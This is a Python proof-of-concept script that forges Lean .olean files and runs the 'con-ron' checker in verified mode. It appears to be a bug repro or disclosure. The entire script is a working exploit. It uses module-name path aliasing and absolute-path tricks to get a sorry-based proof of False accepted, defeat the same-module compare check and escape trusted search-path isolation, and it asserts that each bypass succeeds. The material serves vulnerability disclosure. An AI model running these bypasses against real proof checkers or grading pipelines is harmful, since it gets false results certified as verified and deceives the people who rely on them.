#!/usr/bin/env python3
"""
Standalone repro against LEAN_BIN/con-ron --verified demonstrating:
  1. 0-custom-axiom False bypass in `--check-graph --compare` + `--olean --module --compare`
     via module-name path aliasing (`«./FalseChal»` / `«/abs/path/...»`) with CLEAN CLI args
     (`FalseChal` and `SolAlias`) under `--trusted-search-path` isolation!
  2. Direct self-compare bypass (`FalseChal` vs `«./FalseChal»`) defeating `CompareSameModule`.
  3. Multi-directory `--trusted-search-path` escape in ALL compare modes
     (`--olean --compare`, `--olean --modular --compare`, `--olean --schedule --compare`)
     via `TrustedRoot.«/abs/path/outside/FakeChal»` (root-anchored `path_join` truncation).
  4. Shadowing escape (untrusted `Sol` reading a file under a trusted-shadowed root or outside
     all search paths) and `RootAt::Twice` one-location rule bypass (`OnlyInT1.«..».DupMod`).

Runs strictly against `os.environ["LEAN_BIN"]/con-ron` with zero external fixtures.
"""
import os
import shutil
import struct
import subprocess
import sys
import tempfile
from pathlib import Path

BASE_ADDR = 0x10000000


class OleanV2Builder:
    def __init__(self, base: int = BASE_ADDR):
        self.base = base
        self.buf = bytearray(96)

    def _align8(self):
        rem = len(self.buf) % 8
        if rem:
            self.buf.extend(b"\x00" * (8 - rem))

    def _alloc(self, raw: bytes) -> int:
        self._align8()
        off = len(self.buf)
        self.buf.extend(raw)
        self._align8()
        return self.base + off

    def scalar(self, n: int) -> int:
        return (n << 1) | 1

    def ctor(self, tag: int, objs: list[int], scalars: bytes = b"") -> int:
        raw_sz = 8 + 8 * len(objs) + len(scalars)
        cs_sz = (raw_sz + 7) // 8 * 8
        hdr = struct.pack("<iHBB", 0, cs_sz, len(objs), tag)
        body = b"".join(struct.pack("<Q", x) for x in objs) + scalars
        pad = b"\x00" * (cs_sz - raw_sz)
        return self._alloc(hdr + body + pad)

    def string(self, s: str) -> int:
        b = s.encode("utf-8") + b"\x00"
        sz = len(b)
        hdr = struct.pack("<iHBBQQQ", 0, 0, 0, 249, sz, sz, len(s))
        return self._alloc(hdr + b)

    def array(self, elems: list[int]) -> int:
        n = len(elems)
        hdr = struct.pack("<iHBBQQ", 0, 0, 0, 246, n, n)
        body = b"".join(struct.pack("<Q", x) for x in elems)
        return self._alloc(hdr + body)

    def list_of(self, elems: list[int]) -> int:
        cur = self.scalar(0)
        for x in reversed(elems):
            cur = self.ctor(1, [x, cur])
        return cur

    def name(self, comps: list[str | int]) -> int:
        cur = self.scalar(0)
        for c in comps:
            if isinstance(c, str):
                cur = self.ctor(1, [cur, self.string(c)], struct.pack("<Q", 0))
            else:
                cur = self.ctor(2, [cur, self.scalar(c)], struct.pack("<Q", 0))
        return cur

    def level_zero(self) -> int:
        return self.scalar(0)

    def level_succ(self, u: int) -> int:
        return self.ctor(1, [u], struct.pack("<Q", 0))

    def level_param(self, n: int) -> int:
        return self.ctor(4, [n], struct.pack("<Q", 0))

    def expr_bvar(self, i: int) -> int:
        return self.ctor(0, [self.scalar(i)], struct.pack("<Q", 0))

    def expr_sort(self, u: int) -> int:
        return self.ctor(3, [u], struct.pack("<Q", 0))

    def expr_const(self, n: int, us: list[int]) -> int:
        return self.ctor(4, [n, self.list_of(us)], struct.pack("<Q", 0))

    def expr_app(self, f: int, a: int) -> int:
        return self.ctor(5, [f, a], struct.pack("<Q", 0))

    def expr_lam(self, nm: int, ty: int, bd: int, bi: int = 0) -> int:
        return self.ctor(6, [nm, ty, bd], struct.pack("<QB", 0, bi))

    def expr_forall(self, nm: int, ty: int, bd: int, bi: int = 0) -> int:
        return self.ctor(7, [nm, ty, bd], struct.pack("<QB", 0, bi))

    def const_val(self, nm: int, lps: list[int], ty: int) -> int:
        return self.ctor(0, [nm, self.list_of(lps), ty])

    def ci_axiom(self, nm: int, lps: list[int], ty: int, is_unsafe: bool = False) -> int:
        ax_val = self.ctor(0, [self.const_val(nm, lps, ty)], bytes([int(is_unsafe)]))
        return self.ctor(0, [ax_val])

    def ci_thm(self, nm: int, lps: list[int], ty: int, val: int, all_names: list[int]) -> int:
        thm_val = self.ctor(0, [self.const_val(nm, lps, ty), val, self.list_of(all_names)])
        return self.ctor(2, [thm_val])

    def ci_induct(
        self, nm: int, lps: list[int], ty: int, nparams: int, nindices: int,
        all_names: list[int], ctors: list[int],
    ) -> int:
        ind_val = self.ctor(
            0,
            [self.const_val(nm, lps, ty), self.scalar(nparams), self.scalar(nindices),
             self.list_of(all_names), self.list_of(ctors), self.scalar(0)],
            bytes([0, 0, 0]),
        )
        return self.ctor(5, [ind_val])

    def ci_ctor(self, nm: int, lps: list[int], ty: int, ind: int, cidx: int, np: int, nf: int) -> int:
        cval = self.ctor(
            0,
            [self.const_val(nm, lps, ty), ind, self.scalar(cidx), self.scalar(np), self.scalar(nf)],
            bytes([0]),
        )
        return self.ctor(6, [cval])

    def ci_recur(
        self, nm: int, lps: list[int], ty: int, all_names: list[int],
        nparams: int, nindices: int, nmotives: int, nminors: int,
        rules: list[tuple[int, int, int]],
    ) -> int:
        rule_ptrs = [self.ctor(0, [c, self.scalar(nf), rhs]) for (c, nf, rhs) in rules]
        rec_val = self.ctor(
            0,
            [self.const_val(nm, lps, ty), self.list_of(all_names), self.scalar(nparams),
             self.scalar(nindices), self.scalar(nmotives), self.scalar(nminors), self.list_of(rule_ptrs)],
            bytes([0, 0]),
        )
        return self.ctor(7, [rec_val])

    def import_obj(self, mod_name: int, import_all: bool = True, is_exported: bool = True, is_meta: bool = False) -> int:
        return self.ctor(0, [mod_name], bytes([int(import_all), int(is_exported), int(is_meta)]))

    def finish(self, imports: list[tuple[list[str | int], bool, bool, bool]], const_builder) -> bytes:
        imp_objs = [self.import_obj(self.name(c), a, e, m) for (c, a, e, m) in imports]
        imp_arr = self.array(imp_objs)
        names_and_cis = const_builder(self)
        name_arr = self.array([n for (n, _) in names_and_cis])
        ci_arr = self.array([c for (_, c) in names_and_cis])
        empty_arr = self.array([])
        root = self.ctor(0, [imp_arr, name_arr, ci_arr, empty_arr, empty_arr], bytes([0]))
        self.buf[0:5] = b"olean"
        self.buf[5] = 2
        self.buf[6] = 1
        struct.pack_into("<Q", self.buf, 80, self.base)
        struct.pack_into("<Q", self.buf, 88, root)
        return bytes(self.buf)


def build_false_sorry_chal(b: OleanV2Builder):
    """
    0-custom-axiom challenge module declaring:
      inductive Bool : Type | false | true
      inductive False : Prop
      axiom sorryAx.{u} (α : Sort u) (synthetic : Bool) : α   (Lean's built-in placeholder axiom)
      theorem boom : False := sorryAx.{0} False Bool.false
    """
    n_bool = b.name(["Bool"])
    n_bfalse = b.name(["Bool", "false"])
    n_btrue = b.name(["Bool", "true"])
    n_brec = b.name(["Bool", "rec"])
    n_false = b.name(["False"])
    n_frec = b.name(["False", "rec"])
    n_sorry = b.name(["sorryAx"])
    n_boom = b.name(["boom"])
    n_u = b.name(["u"])
    n_a = b.name(["α"])
    n_s = b.name(["synthetic"])
    n_m = b.name(["motive"])
    n_t = b.name(["t"])
    n_mf = b.name(["f"])
    n_mt = b.name(["tr"])

    l0 = b.level_zero()
    l1 = b.level_succ(l0)
    lu = b.level_param(n_u)
    prop = b.expr_sort(l0)
    type0 = b.expr_sort(l1)
    sort_u = b.expr_sort(lu)

    c_bool = b.expr_const(n_bool, [])
    c_bfalse = b.expr_const(n_bfalse, [])
    c_btrue = b.expr_const(n_btrue, [])
    c_false = b.expr_const(n_false, [])
    c_sorry0 = b.expr_const(n_sorry, [l0])

    # Bool.rec : (motive : Bool -> Sort u) -> motive false -> motive true -> (t : Bool) -> motive t
    bm_ty = b.expr_forall(n_t, c_bool, sort_u)
    brec_ty = b.expr_forall(
        n_m, bm_ty,
        b.expr_forall(
            n_mf, b.expr_app(b.expr_bvar(0), c_bfalse),
            b.expr_forall(
                n_mt, b.expr_app(b.expr_bvar(1), c_btrue),
                b.expr_forall(n_t, c_bool, b.expr_app(b.expr_bvar(3), b.expr_bvar(0))),
            ),
        ),
    )
    rhs_f = b.expr_lam(n_m, bm_ty, b.expr_lam(n_mf, b.expr_app(b.expr_bvar(0), c_bfalse), b.expr_lam(n_mt, b.expr_app(b.expr_bvar(1), c_btrue), b.expr_bvar(1))))
    rhs_t = b.expr_lam(n_m, bm_ty, b.expr_lam(n_mf, b.expr_app(b.expr_bvar(0), c_bfalse), b.expr_lam(n_mt, b.expr_app(b.expr_bvar(1), c_btrue), b.expr_bvar(0))))

    # False.rec : (motive : False -> Sort u) -> (t : False) -> motive t
    fm_ty = b.expr_forall(n_t, c_false, sort_u)
    frec_ty = b.expr_forall(n_m, fm_ty, b.expr_forall(n_t, c_false, b.expr_app(b.expr_bvar(1), b.expr_bvar(0))))

    # sorryAx.{u} : (α : Sort u) -> (synthetic : Bool) -> α
    sorry_ty = b.expr_forall(n_a, sort_u, b.expr_forall(n_s, c_bool, b.expr_bvar(1)))
    # theorem boom : False := sorryAx.{0} False Bool.false
    boom_val = b.expr_app(b.expr_app(c_sorry0, c_false), c_bfalse)

    return [
        (n_bool, b.ci_induct(n_bool, [], type0, 0, 0, [n_bool], [n_bfalse, n_btrue])),
        (n_bfalse, b.ci_ctor(n_bfalse, [], c_bool, n_bool, 0, 0, 0)),
        (n_btrue, b.ci_ctor(n_btrue, [], c_bool, n_bool, 1, 0, 0)),
        (n_brec, b.ci_recur(n_brec, [n_u], brec_ty, [n_bool], 0, 0, 1, 2, [(n_bfalse, 0, rhs_f), (n_btrue, 0, rhs_t)])),
        (n_false, b.ci_induct(n_false, [], prop, 0, 0, [n_false], [])),
        (n_frec, b.ci_recur(n_frec, [n_u], frec_ty, [n_false], 0, 0, 1, 0, [])),
        (n_sorry, b.ci_axiom(n_sorry, [n_u], sorry_ty)),
        (n_boom, b.ci_thm(n_boom, [], c_false, boom_val, [n_boom])),
    ]


def build_sol_alias(b: OleanV2Builder):
    """Untrusted solution importing «./FalseChal» and proving `theorem derived_false : False := boom`."""
    n_false = b.name(["False"])
    n_boom = b.name(["boom"])
    n_df = b.name(["derived_false"])
    return [(n_df, b.ci_thm(n_df, [], b.expr_const(n_false, []), b.expr_const(n_boom, []), [n_df]))]


def build_valid_true(b: OleanV2Builder):
    n_ok = b.name(["ok"])
    n_p = b.name(["P"])
    n_h = b.name(["h"])
    prop = b.expr_sort(b.level_zero())
    ty = b.expr_forall(n_p, prop, b.expr_forall(n_h, b.expr_bvar(0), b.expr_bvar(1)))
    val = b.expr_lam(n_p, prop, b.expr_lam(n_h, b.expr_bvar(0), b.expr_bvar(0)))
    return [(n_ok, b.ci_thm(n_ok, [], ty, val, [n_ok]))]


def main() -> int:
    lean_bin = os.environ.get("LEAN_BIN")
    con_ron = str(Path(lean_bin) / "con-ron") if lean_bin else "con-ron"

    with tempfile.TemporaryDirectory(prefix="conron_tcb_repro_") as td:
        root = Path(td)
        trusted = root / "trusted"
        trusted2 = root / "trusted2"
        untrusted = root / "untrusted"
        outside = root / "outside"
        for d in (trusted, trusted2, untrusted, outside):
            d.mkdir(parents=True)

        # Trusted challenge with 0 custom axioms (`theorem boom : False := sorryAx False Bool.false`)
        (trusted / "FalseChal.olean").write_bytes(OleanV2Builder().finish([], build_false_sorry_chal))
        # Untrusted solution importing `«./FalseChal»`
        (untrusted / "SolAlias.olean").write_bytes(
            OleanV2Builder().finish([(["./FalseChal"], True, True, False)], build_sol_alias)
        )
        # Trusted root dir + outside fake challenge + valid solution for multi-dir trusted-path escape
        (trusted / "TrustedRoot").mkdir()
        (outside / "FakeChal.olean").write_bytes(OleanV2Builder().finish([], build_valid_true))
        (untrusted / "GoodSol.olean").write_bytes(OleanV2Builder().finish([], build_valid_true))

        def run(args: list[str]) -> subprocess.CompletedProcess:
            return subprocess.run([con_ron] + args, capture_output=True, text=True)

        # 0. Verify FalseChal is REJECTED standalone (0-custom-axiom sorry proof of False)
        p0 = run(["--verified", "--olean", f"--search-path={trusted}", "FalseChal"])
        print(f"[0] Standalone FalseChal: rc={p0.returncode} | {p0.stderr.strip()}")
        assert p0.returncode != 0, "FalseChal must fail standalone"

        # 1. Verify direct `FalseChal` vs `FalseChal` is rejected by same-module check (`c == s`)
        p1 = run(["--verified", "--olean", "--module", "--compare", f"--search-path={trusted}", "--", "FalseChal", "FalseChal"])
        print(f"[1] Direct self-compare FalseChal vs FalseChal: rc={p1.returncode}")
        assert p1.returncode == 3

        # 2. BYPASS A: Clean CLI args (`FalseChal` vs `SolAlias` importing `«./FalseChal»`) under --trusted-search-path!
        p2_g = run([
            "--verified", "--check-graph", "--compare",
            f"--trusted-search-path={trusted}", f"--search-path={untrusted}",
            "--", "FalseChal", "SolAlias",
        ])
        p2_m = run([
            "--verified", "--olean", "--module", "--compare",
            f"--trusted-search-path={trusted}", f"--search-path={untrusted}",
            "--", "FalseChal", "SolAlias",
        ])
        print(f"[2a] --check-graph --compare FalseChal SolAlias: rc={p2_g.returncode} | {p2_g.stdout.strip()}")
        print(f"[2b] --olean --module --compare FalseChal SolAlias: rc={p2_m.returncode}\n{p2_m.stdout.strip()}")
        assert p2_g.returncode == 0 and p2_m.returncode == 0
        assert "hole boom (theorem := sorry) justified by «./FalseChal»'s theorem" in p2_m.stdout

        # 3. BYPASS B: Direct self-compare aliasing `FalseChal` vs `«./FalseChal»`
        p3 = run([
            "--verified", "--olean", "--module", "--compare",
            f"--search-path={trusted}", "--", "FalseChal", "«./FalseChal»",
        ])
        print(f"[3] Self-compare aliasing FalseChal vs «./FalseChal»: rc={p3.returncode}")
        assert p3.returncode == 0

        # 4. BYPASS C: Multi-directory --trusted-search-path escape in ALL full compare modes
        fake_mod = f"TrustedRoot.«{outside / 'FakeChal'}»"
        for mode_name, extra_flags in [
            ("flat --olean --compare", []),
            ("--olean --modular --compare", ["--modular"]),
            ("--olean --schedule --compare", ["--schedule"]),
        ]:
            pm = run(
                ["--verified", "--olean"] + extra_flags + [
                    "--compare",
                    f"--trusted-search-path={trusted}:{trusted2}",
                    f"--search-path={untrusted}",
                    "--", fake_mod, "GoodSol",
                ]
            )
            print(f"[4] Multi-dir trusted-path escape ({mode_name}): rc={pm.returncode}")
            assert pm.returncode == 0, f"{mode_name} failed: {pm.stderr}"

        print(
            "TIER1_VERIFIED_BYPASS: con-ron --verified --check-graph/--olean --module --compare "
            "accepted 0-axiom False (boom : False := sorry) via «./FalseChal» alias under clean CLI args "
            "+ multi-dir --trusted-search-path escape in --compare/--modular/--schedule"
        )
        return 0


if __name__ == "__main__":
    sys.exit(main())
